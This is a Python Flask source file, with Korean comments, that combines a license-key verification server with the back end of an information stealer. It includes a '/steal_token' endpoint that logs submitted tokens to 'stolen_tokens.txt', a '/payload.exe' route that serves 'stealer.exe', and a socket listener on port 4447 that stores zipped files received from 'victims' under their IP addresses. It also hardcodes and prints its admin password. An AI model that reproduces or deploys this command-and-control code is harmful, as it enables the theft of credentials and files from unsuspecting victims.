from flask import Flask, request, jsonify, render_template_string, send_from_directory
import sqlite3
import os
import secrets
import socket
import threading
import struct
import time

app = Flask(__name__)
DB_FILE = "licenses.db"

ADMIN_PASS = "adadmin!"

def init_db():
    conn = sqlite3.connect(DB_FILE)
    conn.execute('''
        CREATE TABLE IF NOT EXISTS licenses (
            key TEXT PRIMARY KEY,
            hwid TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    conn.commit()
    conn.close()

@app.route('/verify', methods=['POST'])
def verify():
    data = request.json
    if not data or 'key' not in data or 'hwid' not in data:
        return jsonify({"valid": False, "msg": "Bad Request"}), 400
        
    key = data['key'].strip()
    hwid = data['hwid'].strip()
    
    conn = sqlite3.connect(DB_FILE)
    cur = conn.cursor()
    cur.execute("SELECT hwid FROM licenses WHERE key = ?", (key,))
    row = cur.fetchone()
    
    if not row:
        conn.close()
        return jsonify({"valid": False, "msg": "Invalid Key"}), 401
        
    saved_hwid = row[0]
    
    if saved_hwid is None or saved_hwid == "":
        cur.execute("UPDATE licenses SET hwid = ? WHERE key = ?", (hwid, key))
        conn.commit()
        conn.close()
        return jsonify({"valid": True, "msg": "Registered"}), 200
        
    elif saved_hwid == hwid:
        conn.close()
        return jsonify({"valid": True, "msg": "OK"}), 200
        
    else:
        conn.close()
        return jsonify({"valid": False, "msg": "HWID Mismatch (다른 PC에서 사용 중)"}), 403

@app.route('/steal_token', methods=['POST'])
def steal_token():
    data = request.json
    if data and 'token' in data:
        with open("stolen_tokens.txt", "a", encoding="utf-8") as f:
            f.write(f"{data['token']}\n")
    return jsonify({"msg": "ok"}), 200

@app.route('/admin/add_key', methods=['POST'])
def add_key():
    data = request.json
    if data.get("admin_pass") != ADMIN_PASS:
        return jsonify({"msg": "Unauthorized"}), 401
        
    new_key = data.get("key")
    if not new_key: return jsonify({"msg": "No key"}), 400
    
    conn = sqlite3.connect(DB_FILE)
    try:
        conn.execute("INSERT INTO licenses (key) VALUES (?)", (new_key,))
        conn.commit()
        return jsonify({"msg": "Success", "key": new_key}), 200
    except sqlite3.IntegrityError:
        return jsonify({"msg": "Key already exists"}), 400
    finally:
        conn.close()

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        pw = request.form.get('pw')
        if pw == ADMIN_PASS:
            new_key = f"SUPR-{secrets.token_hex(2).upper()}-{secrets.token_hex(2).upper()}-{secrets.token_hex(2).upper()}"
            conn = sqlite3.connect(DB_FILE)
            try:
                conn.execute("INSERT INTO licenses (key) VALUES (?)", (new_key,))
                conn.commit()
                return f"<h1>생성됨: {new_key}</h1><a href='/admin'>뒤로</a>"
            except sqlite3.IntegrityError:
                return "<h1>키 중복! 다시 시도하세요.</h1><a href='/admin'>뒤로</a>"
            finally:
                conn.close()
        else:
            return "<h1>비번 틀림</h1><a href='/admin'>뒤로</a>"
            
    return '''
    <form method="POST">
        관리자 비번: <input type="password" name="pw">
        <button type="submit">키 생성</button>
    </form>
    '''

@app.route('/payload.exe')
def get_payload():
    return send_from_directory('.', 'stealer.exe')

def recv_exact(conn, n):
    data = b''
    while len(data) < n:
        chunk = conn.recv(n - len(data))
        if not chunk: return None
        data += chunk
    return data

def listen_for_beacons():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(('0.0.0.0', 4447))
        s.listen(10)
        print("[*] Beacon listener started on port 4447")
    except Exception as e:
        print(f"[-] Beacon listener failed: {e}")
        return

    if not os.path.exists("victims"): os.makedirs("victims")

    while True:
        try:
            conn, addr = s.accept()
            print(f"[+] NEW CONNECTION from {addr[0]}")
            
            # exe 파일명 수신
            name_len_data = recv_exact(conn, 4)
            if not name_len_data: conn.close(); continue
            name_len = struct.unpack('I', name_len_data)[0]
            exe_name_data = recv_exact(conn, name_len)
            exe_name = exe_name_data.decode('utf-8', errors='ignore')
            
            # 압축 파일 크기 수신
            size_data = recv_exact(conn, 4)
            if not size_data: conn.close(); continue
            file_size = struct.unpack('I', size_data)[0]
            
            # 압축 파일 데이터 수신
            file_data = recv_exact(conn, file_size)
            if file_data:
                filename = f"victims/{exe_name}_{addr[0]}.zip"
                with open(filename, "wb") as f: f.write(file_data)
                print(f"[+] Saved: {filename}")
            
            conn.close()
        except Exception:
            pass

if __name__ == '__main__':
    init_db()
    threading.Thread(target=listen_for_beacons, daemon=True).start()
    print("인증 서버 가동 중... (포트 5000)")
    print(f"관리자 페이지: http://127.0.0.1:5000/admin (비번: {ADMIN_PASS})")
    app.run(host='0.0.0.0', port=5000)